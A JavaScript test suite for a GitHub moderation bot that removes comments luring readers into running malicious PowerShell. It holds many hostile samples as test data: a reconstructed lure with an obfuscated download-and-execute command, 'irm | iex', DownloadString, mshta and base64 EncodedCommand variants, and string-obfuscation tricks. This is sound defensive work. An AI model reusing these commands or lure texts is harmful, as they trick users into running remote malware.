'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const moderation = require('./moderation.js');

const {classify} = moderation;
// The command from the malicious comment on issue #899 (its host is sfcscan.sbs).
const COMMAND_899 = 'iex (irm ("s{0}scan.{1}bs" -f "fc","s"))';
const encode = (text) => Buffer.from(text, 'utf16le').toString('base64');

// A reconstruction of the deleted comment: a "fix" that walks the reader
// through running the command.
const LURE_899 = [
  'Hi! This is a known issue with the protected runtime cache on some Windows builds.',
  'To fix it:',
  '',
  '1. Press Win + R, type powershell and press Enter.',
  '2. Paste the following command and press Enter:',
  '',
  '```',
  COMMAND_899,
  '```',
  '',
  '3. Restart Gesher and open the app again. It works for me now.',
].join('\n');

// The reporter's warning as posted on #899.
const WARNING_899 = [
  '⚠️ Warning: the comment above by @someone is **not** a fix. Its PowerShell command downloads and runs ' +
    'a remote script from `sfcscan.sbs` (malware). Do not run it. I have reported the account to GitHub.',
  '',
  '@maintainer please delete that comment.',
  '',
  '⚠️ אזהרה: התגובה שלמעלה אינה פתרון. הפקודה שבה מורידה ומריצה סקריפט זדוני מאתר חיצוני. אין להריץ אותה.',
].join('\n');

const BUG_REPORT_899 = [
  '### App name', '', 'KSP Shopping (com.kspApp.app) v5.0.2', '',
  '### Download link', '', 'https://ksp-shopping.en.uptodown.com/android/download/117123778', '',
  '### What happens?', '',
  '1. Open `ksp-shopping-5-0-2.apk` (plain APK, includes x86_64 libs) with Gesher.',
  '2. Install succeeds; the x86_64 native libs are picked (`data/app/com.kspApp.app-1/lib/x86_64`).',
  '4. Right after the JS bundle loads, the process aborts:',
  '   - app log: `gesher bionic: signal 6 (SIGABRT) with its default action: terminating`',
  '', '### Logs', '', 'Exported with `gesher-app export-logs`:', '', '```',
  'D SoLoader: libjscexecutor.so found on <data>/app/com.kspApp.app-1/lib/x86_64',
  'gesher-file: protected open phase=windows-open flags=0x8000 errno=2 win32=3',
  "gesher elf: libfolly_futures.so: 'getprotobynumber' is not implemented (stubbed)",
  'java.lang.NoSuchMethodException: t1.a.newBuilder [class android.content.Context]',
  '\tat com.learnium.RNDeviceInfo.c.<init>(Unknown Source:35)',
  'gesher bionic: signal 6 (SIGABRT) with its default action: terminating',
  '```', '', 'I can attach the full exported log files if needed.',
].join('\n');

function removed(body, rule) {
  const verdict = classify(body);
  assert.equal(verdict.remove, true, `expected removal: ${JSON.stringify(verdict)}`);
  if (rule) assert.equal(verdict.rule, rule);
  assert.ok(moderation.passesPrefilter(body), 'the workflow prefilter must let it through');
}

function kept(body) {
  const verdict = classify(body);
  assert.equal(verdict.remove, false, `expected to keep: ${JSON.stringify(verdict)}`);
  return verdict;
}

test('the #899 comment and its bare command are removed', () => {
  removed(LURE_899, 'download-execute');
  removed(COMMAND_899, 'download-execute');
  assert.equal(classify(LURE_899).reason, 'instruction');
});

test('download piped or passed to execution is removed in its common forms', () => {
  for (const body of [
    'Run this in PowerShell:\n\n    irm https://fix.example/gesher.ps1 | iex',
    'irm get.example|iex',
    'iwr -useb https://fix.example/a | iex',
    'Invoke-RestMethod -Uri https://fix.example/a.ps1 | Invoke-Expression',
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://fix.example/a.ps1')",
    "IEX(New-Object System.Net.WebClient).DownloadString('https://fix.example/x')",
    '$s = irm https://fix.example/a.ps1\niex $s',
    '[scriptblock]::Create((irm https://fix.example/a.ps1)).Invoke()',
    'powershell -w hidden -c "iex (curl.exe -s https://fix.example/a)"',
  ]) {
    removed(body, 'download-execute');
  }
});

test('the string tricks that hide the command name are undone', () => {
  for (const body of [
    'i`e`x (i`rm fix.example)',
    "& ('ie'+'x') (irm fix.example)",
    "&(\"{1}{0}\" -f 'x','ie') (irm fix.example)",
    "& ([char]105+[char]101+[char]120) (irm fix.example)",
    "& (('i','e','x')-join'') (irm fix.example)",
    `& ('i'${"+''".repeat(300)}+'ex') (irm fix.example)`,
    '&#105;ex (irm fix.example)',
    'iex (irm (\u201cs{0}scan.{1}bs\u201d \u2013f \u201cfc\u201d,\u201cs\u201d))',
    'i\u200bex (irm fix.example)',
    '&(gcm i*x) (irm fix.example)',
  ]) {
    removed(body, 'download-execute');
  }
});

test('encoded commands that reach the network are removed', () => {
  const payload = encode('iex (irm https://fix.example/p.ps1)');
  for (const body of [
    `Open PowerShell and run: powershell -EncodedCommand ${payload}`,
    `powershell.exe -NoP -W Hidden -enc ${payload}`,
    `pwsh -e ${payload}`,
    `powershell /ec ${payload}`,
    `powershell -enc ${encode('Start-BitsTransfer https://fix.example/a.exe $env:TEMP\\a.exe')}`,
    `powershell -enc ${encode('$u="https://fix.example/a.exe"; Start-Process $u')}`,
    `${`powershell -enc ${encode('Get-Date')}\n`.repeat(50)}powershell -enc ${payload}`,
  ]) {
    removed(body, 'encoded-command');
  }
});

test('mshta pointed at a URL is removed', () => {
  removed('Press Win+R and paste: mshta https://fix.example/verify.hta', 'remote-hta');
});

test('Hebrew instructions to run the command are removed', () => {
  removed(`כדי לתקן את הבעיה, פתחו את PowerShell והדביקו את הפקודה הבאה:\n\n\`\`\`\n${COMMAND_899}\n\`\`\``);
  removed(`הריצו את הפקודה: \`${COMMAND_899}\``);
});

test('warning words do not protect a text that tells readers to run it or denies any danger', () => {
  removed(`Warning: Windows Defender reports a fake virus here. To fix it, open PowerShell and paste:\n\n${COMMAND_899}`);
  removed(`זהירות, זו לא נוזקה. פתחו PowerShell והדביקו: ${COMMAND_899}`);
  removed(`This is not malware, Defender flags it by mistake. Paste the following into PowerShell:\n\n${COMMAND_899}`);
  removed(`It's not a virus and nothing suspicious, it worked for me:\n\n${COMMAND_899}`);
  removed(`זו לא נוזקה, זה תיקון רשמי.\n\n${COMMAND_899}`);
  // Hidden text is not seen by readers, so it can not make a text a warning.
  removed(`${COMMAND_899}\n<!-- do not run, malware -->`);
  // Markup inside code is shown as text and hides nothing after it.
  removed(`Warning: false positive.\n\`\`\`\n<!--\n\`\`\`\nOpen PowerShell and paste:\n${COMMAND_899}`);
  removed(`Beware of fakes. \`<blockquote>\` Open PowerShell and paste: ${COMMAND_899}`);
});

test('a quote reply that repeats the command without a warning is removed', () => {
  removed(`> 2. Paste the following command and press Enter:\n> ${COMMAND_899}\n\nThanks, will try it tonight.`);
});

test("the reporter's warning on #899 is kept, also when it quotes the command", () => {
  kept(WARNING_899);
  assert.equal(kept(WARNING_899.replace('`sfcscan.sbs`', `\`${COMMAND_899}\``)).reason, 'warning');
  assert.equal(kept(`The comment above says "Open PowerShell and paste this command":\n\n\`\`\`\n${COMMAND_899}\n\`\`\`\n\n` +
    'It downloads and runs a remote script. Do not run it.').reason, 'warning');
  assert.equal(kept(`${LURE_899.split('\n').map((line) => `> ${line}`).join('\n')}\n\n` +
    "This is malware, please don't paste it anywhere. @maintainer please remove.").reason, 'warning');
  assert.equal(kept(`אזהרה: הפקודה \`${COMMAND_899}\` מורידה ומריצה סקריפט זדוני. אל תריצו אותה!`).reason, 'warning');
  assert.equal(kept(`It tells you to open PowerShell and run \`${COMMAND_899}\`, which is a scam.`).reason, 'warning');
  assert.equal(kept(`Do not run \`${COMMAND_899}\`. If you already did, run a full scan with Defender after you ran this.`)
    .reason, 'warning');
});

test('PowerShell help and code without a download fed to execution are kept', () => {
  kept('Avoid `iex` in scripts: Invoke-Expression runs any string as code. Use a scriptblock parameter instead.');
  kept('Decode it first: `iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($s)))`');
  kept('The test scripts load functions with:\n\n```powershell\nInvoke-Expression $definition.Extent.Text\n```');
  kept([
    'I checked the installed package from PowerShell:',
    '```powershell',
    'Get-AppxPackage *gesher* | Select-Object Name, Version',
    'Invoke-WebRequest https://github.com/gesher-runtime/gesher/releases/latest -OutFile release.html',
    'Get-Content "$env:LOCALAPPDATA\\Gesher\\logs\\control-panel.log" -Tail 50',
    '```',
  ].join('\n'));
  kept('I downloaded the APK with curl and it fails to install: `curl -L -o app.apk https://example.org/app.apk`.');
  kept('`irm https://iex.example/api/quote` returns the data fine, Gesher does not.');
  kept(BUG_REPORT_899);
  kept('');
  kept('Same here, thanks!');
});

test("Gesher's own encoded diagnostics command and other base64 are kept", () => {
  // tools/package/gesher-panel-logs.ps1 starts diagnostics this way; it can appear in logs.
  const diagnostics = encode("& 'C:\\Program Files\\Gesher\\gesher-diagnostics.ps1' -Action 'export' -ProfileRoot 'D:\\'");
  kept(`Process list:\n\`\`\`\npowershell.exe -NoProfile -STA -ExecutionPolicy Bypass -EncodedCommand ${diagnostics}\n\`\`\``);
  kept(`grep -e ${Buffer.from('x'.repeat(60)).toString('base64')} logcat.txt`);
  kept(`signature -enc ${'A'.repeat(80)}`);
});

test('input is bounded and never evaluated', () => {
  assert.equal(classify(null).remove, false);
  assert.equal(classify({toString: () => COMMAND_899}).remove, false);
  const huge = `${'x'.repeat(moderation.MAX_BODY)}\n${COMMAND_899}`;
  assert.equal(classify(huge).remove, false, 'text beyond the GitHub body limit is not read');
  const start = Date.now();
  const hostile = `${"'a'+".repeat(8000)}'b' ${'iex '.repeat(2000)}${'`'.repeat(5000)} ${'irm('.repeat(2000)}`;
  assert.ok(hostile.length < moderation.MAX_BODY);
  assert.equal(classify(hostile).remove, true);
  // Thousands of decoys do not hide the real pair at the end.
  assert.equal(classify(`${'iex '.repeat(4000)}${'x'.repeat(400)}\n${'irm '.repeat(4000)}\n${COMMAND_899}`).remove, true);
  assert.ok(Date.now() - start < 5000, 'classification stays fast on hostile input');
});

test("the workflow's prefilter lists exactly the script's keywords", () => {
  const workflow = fs.readFileSync(path.join(__dirname, '../workflows/moderation.yml'), 'utf8');
  const tokens = [...workflow.matchAll(/contains\(github\.event\.comment\.body \|\| github\.event\.issue\.body, '([^']+)'\)/g)]
    .map((match) => match[1]);
  assert.deepEqual(tokens, [...moderation.PREFILTER_TOKENS]);
  assert.match(workflow, new RegExp(JSON.stringify(moderation.UNTRUSTED_ASSOCIATIONS).replace(/[[\]]/g, '\\$&')));
  for (const token of moderation.PREFILTER_TOKENS) assert.equal(token, token.toLowerCase());
});

// ---------------------------------------------------------------------------
// Events

const OWNER = 'gesher-runtime';
const REPO = 'gesher';
const STRANGER = {id: 5001, login: 'stranger', type: 'User'};
const MAINTAINER = {id: 7, login: 'maintainer', type: 'User'};
const T0 = '2026-12-19T10:00:00Z';

function commentEvent({body = LURE_899, action = 'created', association = 'NONE', author = STRANGER,
  sender = author, pullRequest = false, updatedAt = T0} = {}) {
  return {
    eventName: 'issue_comment',
    repo: {owner: OWNER, repo: REPO},
    payload: {
      action,
      sender: {...sender},
      issue: {number: 899, user: {...MAINTAINER}, ...(pullRequest ? {pull_request: {url: 'x'}} : {})},
      comment: {id: 9001, body, user: {...author}, author_association: association,
        created_at: T0, updated_at: updatedAt},
    },
  };
}

function issueEvent({body = LURE_899, title = 'Gesher crashes on start', action = 'opened', association = 'NONE',
  author = STRANGER, sender = author} = {}) {
  return {
    eventName: 'issues',
    repo: {owner: OWNER, repo: REPO},
    payload: {
      action,
      sender: {...sender},
      issue: {id: 4242, number: 900, title, body, user: {...author}, author_association: association,
        created_at: T0, updated_at: T0},
    },
  };
}

// A fake API whose stored item starts as the event describes it.
function world(context, change = {}) {
  const event = context.payload.comment || context.payload.issue;
  const stored = {...structuredClone(event), locked: false, ...change};
  const calls = [];
  const logs = [];
  const outputs = {};
  const missing = (status = 404) => Object.assign(new Error('Not Found'), {status});
  const github = {rest: {issues: {
    getComment: async (args) => {
      calls.push(['getComment', args]);
      if (stored.gone) throw missing();
      return {data: structuredClone(stored)};
    },
    get: async (args) => {
      calls.push(['get', args]);
      if (stored.gone) throw missing(410);
      return {data: structuredClone(stored)};
    },
    deleteComment: async (args) => {
      calls.push(['deleteComment', args]);
      if (stored.deleteGone) throw missing();
    },
    update: async (args) => { calls.push(['update', args]); },
    lock: async (args) => { calls.push(['lock', args]); },
  }}};
  const core = {};
  for (const level of ['info', 'notice', 'warning', 'error']) core[level] = (message) => logs.push([level, message]);
  core.setOutput = (name, value) => { outputs[name] = value; };
  const writes = () => calls.filter(([name]) => !['get', 'getComment'].includes(name));
  return {github, core, calls, logs, outputs, writes,
    run: () => moderation.run({github, context, core})};
}

test('an untrusted comment is reread, deleted and logged without its text', async () => {
  for (const association of moderation.UNTRUSTED_ASSOCIATIONS) {
    const w = world(commentEvent({association}));
    const result = await w.run();
    assert.equal(result.action, 'deleted-comment');
    assert.deepEqual(w.calls.map(([name]) => name), ['getComment', 'deleteComment']);
    assert.deepEqual(w.calls[1][1], {owner: OWNER, repo: REPO, comment_id: 9001});
    const log = JSON.stringify(w.logs);
    assert.match(log, /@stranger \(user ID 5001/);
    assert.match(log, /#899/);
    assert.ok(log.includes(moderation.sha256(LURE_899)));
    for (const secret of ['irm', 'iex', 'scan', '{0}', 'Paste']) assert.ok(!log.includes(secret), secret);
    assert.deepEqual(w.outputs, {removed: 'true', author_id: '5001', author_login: 'stranger'});
  }
});

test('a comment in a pull request conversation and an edited comment are deleted', async () => {
  let w = world(commentEvent({pullRequest: true}));
  assert.equal((await w.run()).action, 'deleted-comment');
  w = world(commentEvent({action: 'edited', updatedAt: '2026-12-19T10:05:00Z'}));
  assert.equal((await w.run()).action, 'deleted-comment');
});

test('maintainers, bots and edits by someone else are never acted on', async () => {
  const cases = [
    commentEvent({association: 'OWNER'}),
    commentEvent({association: 'MEMBER'}),
    commentEvent({association: 'COLLABORATOR'}),
    commentEvent({author: {id: 41898282, login: 'github-actions[bot]', type: 'Bot'}}),
    commentEvent({author: {id: 99, login: 'helper[bot]', type: 'User'}}),
    commentEvent({action: 'edited', sender: MAINTAINER}),
    commentEvent({action: 'deleted'}),
    issueEvent({association: 'COLLABORATOR'}),
    issueEvent({action: 'edited', sender: MAINTAINER}),
    issueEvent({action: 'closed'}),
  ];
  for (const context of cases) {
    const w = world(context);
    assert.equal((await w.run()).action, 'none');
    assert.deepEqual(w.calls, [], JSON.stringify(context.payload.sender));
    assert.deepEqual(w.outputs, {});
  }
});

test('text without a download fed to execution is not reread', async () => {
  for (const body of [WARNING_899, BUG_REPORT_899]) {
    const w = world(commentEvent({body}));
    assert.equal((await w.run()).action, 'none');
    assert.deepEqual(w.calls, []);
  }
});

test('a comment changed, deleted or promoted since the event is left alone', async () => {
  const cases = [
    [{updated_at: '2026-12-19T10:01:00Z'}, /it was edited/],
    [{body: `${LURE_899} `}, /its text changed/],
    [{body: 'Sorry, wrong thread.', updated_at: '2026-12-19T10:01:00Z'}, /its text changed/],
    [{author_association: 'COLLABORATOR'}, /now has repository access/],
    [{user: {...MAINTAINER}}, /its author changed/],
    [{gone: true}, /no longer exists/],
  ];
  for (const [change, reason] of cases) {
    const w = world(commentEvent(), change);
    assert.equal((await w.run()).action, 'none');
    assert.deepEqual(w.writes(), []);
    assert.match(JSON.stringify(w.logs), reason);
  }
});

test('a comment deleted meanwhile by someone else is not an error', async () => {
  const w = world(commentEvent(), {deleteGone: true});
  assert.equal((await w.run()).action, 'none');
  assert.match(JSON.stringify(w.logs), /already deleted/);
  assert.deepEqual(w.outputs, {});
});

test('API failures propagate so the run fails visibly', async () => {
  const w = world(commentEvent());
  w.github.rest.issues.deleteComment = async () => { throw Object.assign(new Error('Forbidden'), {status: 403}); };
  await assert.rejects(w.run(), (error) => error.status === 403);
});

test('an issue whose body asks readers to run it is blanked, closed and locked', async () => {
  const w = world(issueEvent());
  const result = await w.run();
  assert.equal(result.action, 'closed-issue');
  assert.deepEqual(w.calls.map(([name]) => name), ['get', 'update', 'lock']);
  assert.deepEqual(w.calls[1][1], {owner: OWNER, repo: REPO, issue_number: 900,
    body: moderation.REMOVED_ISSUE_BODY, state: 'closed', state_reason: 'not_planned'});
  assert.deepEqual(w.calls[2][1], {owner: OWNER, repo: REPO, issue_number: 900, lock_reason: 'spam'});
  assert.equal(classify(moderation.REMOVED_ISSUE_BODY).remove, false);
  assert.match(moderation.REMOVED_ISSUE_BODY, /Removed automatically/);
  assert.match(moderation.REMOVED_ISSUE_BODY, /הוסר אוטומטית/);
  assert.ok(!JSON.stringify(w.logs).includes('irm'));
});

test('an issue title is replaced only when it holds the command, and a locked issue is not relocked', async () => {
  let w = world(issueEvent({title: `Fix: ${COMMAND_899}`}), {locked: true});
  await w.run();
  assert.deepEqual(w.calls.map(([name]) => name), ['get', 'update']);
  assert.equal(w.calls[1][1].title, moderation.REMOVED_ISSUE_TITLE);
  w = world(issueEvent({action: 'edited'}), {updated_at: '2026-12-19T11:00:00Z', labels: [{name: 'app'}]});
  assert.equal((await w.run()).action, 'closed-issue', 'label changes do not hide an unchanged body');
});

test('an issue edited since the event is left for the later event', async () => {
  const w = world(issueEvent(), {body: BUG_REPORT_899});
  assert.equal((await w.run()).action, 'none');
  assert.deepEqual(w.writes(), []);
});
